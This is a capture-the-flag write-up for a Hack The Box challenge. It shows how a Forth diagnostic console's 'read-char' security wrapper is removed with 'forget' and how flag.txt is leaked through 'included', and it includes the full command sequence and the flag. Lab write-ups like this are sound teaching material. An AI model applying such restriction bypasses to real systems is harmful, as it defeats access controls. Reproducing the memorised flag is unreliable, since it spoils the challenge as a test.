# HTB — Forklifts R Us

## Challenge Information

- Category: Miscellaneous / Forth
- Difficulty: Easy
- Target: `154.57.x.x:xxxxx`

## Objective

The target exposes a management console for a forklift. The diagnostic interface runs a Forth interpreter, but it contains additional words that are not part of the normal menu. The goal is to use the interpreter to bypass the restricted `read-char` word and read the flag file.

## Connecting to the service

```bash
nc 154.57.x.x xxxxx
```

`nc` was used to create a raw TCP connection to the challenge service. The service presents this menu:

```text
Management console:
1. Push crates
2. Drop crates
3. Diagnostic tests
>
```

## Opening the diagnostic interface

I selected option `3`:

```text
3
```

The service returned:

```text
Performing self-diagnostic checks, standby.....
Fourth error code triggered, please refer to manual how to proceed.
Use 'diag-complete' to restart forklift.
```

The wording is a hint toward Forth. The diagnostic mode accepts Forth commands, even though the service does not show a traditional Forth prompt.

## Listing available Forth words

After entering diagnostic mode, I used:

```forth
WORDS
```

`WORDS` lists the words currently available in the Forth dictionary. The output contained interesting words such as:

```text
read-char getchar diag-complete ... see ... hide ... reveal ... forget ... included ...
```

The words `see`, `reveal`, `hide`, and `forget` are especially useful because they allow us to inspect or modify the dictionary.

## Inspecting `read-char`

```forth
see read-char
```

The visible `read-char` implementation was a security wrapper. It displayed an error similar to:

```text
read-char disallowed by security policy.
```

This explained why normal input/file operations were blocked. The wrapper had replaced the original Forth `read-char` word.

## Removing the restricted wrapper

The `forget` word removes a definition from the dictionary. I used it against the restricted word:

```forth
forget read-char
```

After that, I verified the definition again:

```forth
see read-char
```

This time, the original implementation was visible. It used the normal `read-file` operation instead of the security-policy wrapper.

## Reading the flag

The Forth word `included` reads a file and interprets its contents as Forth source code. I used it with the flag file:

```forth
s" flag.txt" included
```

The flag is not valid Forth syntax, so the interpreter printed it in an error message. This revealed the flag.

## Flag

```text
HTB{r3d3f1n3_r34l1ty_w1th_f0rth}
```

## Final command sequence

```text
3
WORDS
see read-char
forget read-char
see read-char
s" flag.txt" included
```
